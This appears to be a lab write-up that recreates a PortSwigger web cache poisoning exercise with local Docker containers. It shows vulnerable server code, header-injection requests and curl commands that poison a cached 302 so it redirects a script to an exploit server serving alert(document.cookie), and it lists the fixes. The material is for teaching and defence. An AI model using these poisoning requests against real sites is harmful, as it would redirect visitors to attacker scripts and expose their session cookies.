# Lab: Web cache poisoning with multiple headers

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Python/aiohttp + Docker)
>
> **Original lab ID format:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Objective:** poison the cache with a response that executes `alert(document.cookie)` in the visitor's browser. A user visits the home page roughly once a minute.
> **Hint:** the lab supports both `X-Forwarded-Host` and `X-Forwarded-Scheme`.

A hands-on, white-box recreation: instead of black-box clicking, you read the exact source that makes the cache cacheable-but-poisonous, trace the request flow through an in-process cache layer, and reproduce the official solution byte-for-byte against your own containers.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

The lab uses the public wildcard DNS **`lvh.me`** (→ `127.0.0.1`), so no `hosts`-file editing is needed:

| Service | URL | What it runs |
|---|---|---|
| `lab` | http://academy.lvh.me:3200 | **Vulnerable** server (`server.py`) — attack this one |
| `lab-secure` | http://academy.lvh.me:3201 | **Fixed** server (`secure_server.py`) — compare |
| `exploit-server` (editor) | http://localhost:8892 | Attacker infra — edit & store the payload |
| `exploit-server` (payload) | https://localhost:9444/resources/js/tracking.js | The poisoned script target (self-signed cert — accept the warning or use `--ignore-certificate-errors`) |

No Docker? `pip install -r requirements.txt`, then `python server.py` (Python ≥ 3.11).

```bash
# Rebuild after editing code
docker compose up --build -d
# Flush the app's cache (re-do the lab cleanly)
curl -s 'http://127.0.0.1:3200/reset' -H 'Host: academy.lvh.me:3200' >/dev/null
```

---

## 2. The challenge

The store's home page loads a tracking script:

```html
<script type="text/javascript" src="/resources/js/tracking.js"></script>
```

The app is fronted by a **cache** that stores GET responses keyed *only on the
request URL* (path + query). Behind it, the app builds an **HTTPS redirect**
from two attacker-controllable headers:

```
X-Forwarded-Scheme: nothttps        → "the reverse proxy terminated TLS, force me to https"
X-Forwarded-Host:   <attacker host> → the redirect's hostname
```

A single request with those two headers poisons the cache entry for that URL:
from then on, **any** request to the same URL — even a completely clean one with
no headers — gets the attacker's 302 redirect. When the victim's browser asks
for `/resources/js/tracking.js`, the cache serves the poisoned redirect, the
browser follows it to the exploit server, and the attacker's script runs in the
lab's origin → `alert(document.cookie)`.

Start here:

```
http://academy.lvh.me:3200/
```

---

## 3. Step-by-step solution (mirrors the official one, on local hosts)

### Step 1 — find the cacheable asset

Load the home page and observe the request for `/resources/js/tracking.js`.
In Burp (or DevTools), look at the response headers:

```
X-Cache: miss
```

The URL is cacheable. (Re-requesting the same URL later would show `X-Cache: hit`.)

![Step 1 - home page loading tracking.js](evidence/step-1-home.png)

### Step 2 — confirm X-Forwarded-Scheme triggers a redirect

Send the request with a cache-buster query parameter and the
`X-Forwarded-Scheme: nothttps` header:

```
GET /resources/js/tracking.js?cb=1
X-Forwarded-Scheme: nothttps
```

→ **302**, `Location: https://academy.lvh.me:3200/resources/js/tracking.js?cb=1`
(any value other than `https` is treated as "the proxy terminated TLS").

### Step 3 — combine with X-Forwarded-Host to control the redirect target

Add the second header:

```
GET /resources/js/tracking.js?cb=1
X-Forwarded-Scheme: nothttps
X-Forwarded-Host: example.com
```

→ **302**, `Location: https://example.com/resources/js/tracking.js?cb=1`

The attacker controls the redirect's host. **This is the sink.**

### Step 4 — poison the clean URL (remove the cache-buster)

The victim's browser requests the URL **without** a query string, so the stored
entry must be keyed on the clean URL. Re-send exactly that:

```
GET /resources/js/tracking.js
X-Forwarded-Scheme: nothttps
X-Forwarded-Host: localhost:9444      ← our exploit server
```

→ 302, `Location: https://localhost:9444/resources/js/tracking.js`, `X-Cache: miss`
(the response is now stored).

### Step 5 — verify the poisoning (clean request, no headers)

Send the same URL with **no** `X-Forwarded-*` headers at all:

```
GET /resources/js/tracking.js
```

→ **302**, `Location: https://localhost:9444/resources/js/tracking.js`, **`X-Cache: hit`**

The cache serves the poisoned entry to a completely clean request. This is the
whole attack in one line: the cache key never included the headers that the
response depends on.

Raw transcript ([evidence/raw-poison-transcript.txt](evidence/raw-poison-transcript.txt)):

```text
--- POISON REQUEST (clean URL, attacker headers) ---
GET /resources/js/tracking.js   Host: academy.lvh.me:3200
X-Forwarded-Scheme: nothttps
X-Forwarded-Host: localhost:9444
=> HTTP 302  Location: https://localhost:9444/resources/js/tracking.js  X-Cache: miss

--- VICTIM REQUEST (clean, NO headers; same URL) ---
GET /resources/js/tracking.js   Host: academy.lvh.me:3200
=> HTTP 302  Location: https://localhost:9444/resources/js/tracking.js  X-Cache: hit

--- EXPLOIT SERVER (https://localhost:9444/resources/js/tracking.js) ---
=> HTTP 200  body: alert(document.cookie)
```

### Step 6 — stage the payload on the exploit server

Open the editor at **http://localhost:8892** — the stored body for
`/resources/js/tracking.js` defaults to the lab objective:

```
alert(document.cookie)
```

![Step 2 - exploit server editor](evidence/step-2-exploit-editor.png)

Verify it's served over HTTPS (the redirect's scheme):

```
GET https://localhost:9444/resources/js/tracking.js
→ 200, body: alert(document.cookie)
```

![Step 3 - exploit payload served over HTTPS](evidence/step-3-exploit-payload.png)

### Step 7 — deliver

Re-load the home page (or directly `/resources/js/tracking.js`) in a browser
whose request is served by the poisoned cache: the browser follows the 302 to
`https://localhost:9444/resources/js/tracking.js` and executes
`alert(document.cookie)` **in the lab's origin** — the cookie value is the
victim's. Keep re-poisoning (the entry expires after `CACHE_TTL` seconds,
default 60) until the victim's visit lands on the poisoned window.

---

## 4. White-box: what the vulnerable code actually looks like

Everything below is in [`lab_common.py`](lab_common.py) — study the comments
in place. The three moving parts:

**① The sink — the redirect built from attacker headers** (`build_redirect`):

```python
xfs = request.headers.get("X-Forwarded-Scheme", "").lower()
if xfs and xfs != "https":
    host = request.headers.get("X-Forwarded-Host", "") or request.host
    qs = request.query_string
    url = f"https://{host}{request.path}" + (("?" + qs) if qs else "")
    return web.HTTPFound(url)          # ← fully attacker-controlled Location
```

**② The cache keys ONLY on the URL** (`cache_key` / `cache_middleware`):

```python
key = request.path + (("?" + qs) if qs else "")
# ... header variants are NOT part of the key ...  ← the flaw
```

**③ The cache stores 302 responses and replays them** (`cache_store`):

```python
if request.method != "GET": return resp
if resp.status not in (200, 302): return resp
CACHE[cache_key(request)] = { "status": resp.status, "headers": ... }
```

**Data flow of the attack:**

```
attacker
   │  GET /resources/js/tracking.js
   │  X-Forwarded-Scheme: nothttps
   │  X-Forwarded-Host:  localhost:9444
   ▼
cache middleware → miss → handler
   ├─ build_redirect(): 302 Location: https://localhost:9444/resources/js/tracking.js
   └─ cache_store(): key = "/resources/js/tracking.js" (NO query, NO headers)
   │
   ▼  (victim later)
GET /resources/js/tracking.js   (clean, no headers)
   ▼
cache middleware → HIT → replay: 302 → https://localhost:9444/…
   ▼
victim browser fetches exploit script → alert(document.cookie) runs
```

Why the cache is the enabler: the vulnerable response depends on
`X-Forwarded-Scheme` + `X-Forwarded-Host`, but the cache key ignores them —
the classic **unkeyed-input** cache poisoning pattern. The 302 itself is
cacheable (no `Set-Cookie`, GET, status 302), which is why the poison sticks.

The exploit requires three conditions:

```text
Response depends on a request header that is NOT part of the cache key
        +
The response is cacheable (GET, no Set-Cookie, 2xx/3xx)
        +
The cached variant is reachable by a clean request to the same URL
        =
One malicious request poisons the URL for every subsequent visitor
```

---

## 5. Cache-poisoning concepts you can observe in this lab

1. **Unkeyed vs keyed inputs.** Everything that changes the response must be in
   the cache key. Here the key is only `path + query`; the two
   `X-Forwarded-*` headers go unkeyed, so an attacker can inject response
   content (the redirect) for other users.
2. **Cache keys and cache-busters.** A *cache-buster* is a unique query
   parameter that keeps your tests out of the shared cache. The final poison
   must be on the **clean** URL (no query), because that is what the victim's
   browser requests.
3. **Header trust boundaries.** `X-Forwarded-Host` / `X-Forwarded-Scheme` are
   only safe when set by a trusted reverse proxy. An origin that blindly
   honours them from any client hands the attacker the redirect hostname.
4. **302 responses are cacheable.** "Redirect" ≠ "don't cache". Any cacheable,
   keyed URL that returns an attacker-influenced redirect can be used to send
   visitors to an external host — often with their cookies on the follow-up
   request to the attacker's domain (a *session-hijacking* primitive).
5. **`Vary` is the cache's way of keying on headers.** Adding
   `Vary: X-Forwarded-Host, X-Forwarded-Scheme` makes the cache store separate
   variants per header value — the official, minimal fix for unkeyed inputs.

---

## 6. Verification without a browser

```bash
# 1) Asset is cacheable (initial miss)
curl -si 'http://127.0.0.1:3200/resources/js/tracking.js' -H 'Host: academy.lvh.me:3200' | grep -iE 'HTTP|X-Cache'

# 2) X-Forwarded-Scheme alone → 302 to same URL over https
curl -si 'http://127.0.0.1:3200/resources/js/tracking.js?cb=1' -H 'Host: academy.lvh.me:3200' -H 'X-Forwarded-Scheme: nothttps' | grep -iE 'HTTP|location'

# 3) + X-Forwarded-Host → Location is attacker-controlled
curl -si 'http://127.0.0.1:3200/resources/js/tracking.js?cb=1' -H 'Host: academy.lvh.me:3200' -H 'X-Forwarded-Scheme: nothttps' -H 'X-Forwarded-Host: example.com' | grep -iE 'HTTP|location'

# 4) poison the CLEAN URL → then a clean request gets the poisoned cache hit
curl -si 'http://127.0.0.1:3200/resources/js/tracking.js' -H 'Host: academy.lvh.me:3200' -H 'X-Forwarded-Scheme: nothttps' -H 'X-Forwarded-Host: localhost:9444' | grep -iE 'HTTP|location|X-Cache'
curl -si 'http://127.0.0.1:3200/resources/js/tracking.js' -H 'Host: academy.lvh.me:3200' | grep -iE 'HTTP|location|X-Cache'
# → HTTP 302, Location: https://localhost:9444/…, X-Cache: hit   ← poisoned

# 5) exploit server serves the script over https
curl -sk 'https://localhost:9444/resources/js/tracking.js'      # → alert(document.cookie)
```

---

## 7. The fixes ([`secure_server.py`](secure_server.py))

The secure build applies two fixes, mapped onto the vulnerable code:

```python
# FIX #1 — the cache varies on the headers that change the response
resp.headers["Vary"] = "X-Forwarded-Host, X-Forwarded-Scheme"
```

```python
# FIX #2 — don't build redirects from unvalidated headers
def build_redirect(request):
    if app_secure():
        return None          # no trusted proxy configured → ignore both headers
```

Observably (run the same requests against port **3201**):

| Attack input | Vulnerable (3200) | Fixed (3201) |
|---|---|---|
| `X-Forwarded-Scheme: nothttps` on tracking.js | **302** https redirect | 200 (headers ignored) |
| `+ X-Forwarded-Host: localhost:9444` | 302 → attacker host | 200 (headers ignored) |
| clean request after poison | **302 to exploit server** (`X-Cache: hit`) | 200 real script (`X-Cache: hit`, `Vary` present) |

Production-grade defence in depth for this class of bug goes further:

- **Only trust `X-Forwarded-*` from known reverse proxies** (validate the
  immediate peer, e.g. loopback/proxy IPs) — never from any client.
- **Keep user-controlled inputs out of redirect URLs**; build the target from
  validated configuration, or use a relative Location and let the proxy add
  scheme/host.
- **Treat every header that affects the response as keyed**: `Vary` on
  `X-Forwarded-Host`, `X-Forwarded-Scheme`, `Host`, etc., or normalise and
  strip them before the cache decision.
- **Don't cache 3xx responses by default** unless the redirect is fully
  internal and keyed.

---

## 8. Learning checklist

- [ ] Explain why the cache key (URL only) is the root cause of this class of poisoning.
- [ ] Explain what `X-Forwarded-Scheme` and `X-Forwarded-Host` do and why they must be proxy-only.
- [ ] Explain why the 302 is cacheable and why the poison survives for ~60 s.
- [ ] Explain why the final poison must use the clean URL (no cache-buster).
- [ ] Demonstrate a poisoned cache hit with a clean request (no headers).
- [ ] Verify the same attack fails against the fixed build (3201) and explain why.
- [ ] Explain how `Vary` fixes unkeyed inputs in a cache.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [Web cache poisoning with multiple headers](https://portswigger.net/web-security/web-cache-poisoning/exploiting-labs/lab-web-cache-poisoning-with-multiple-headers).*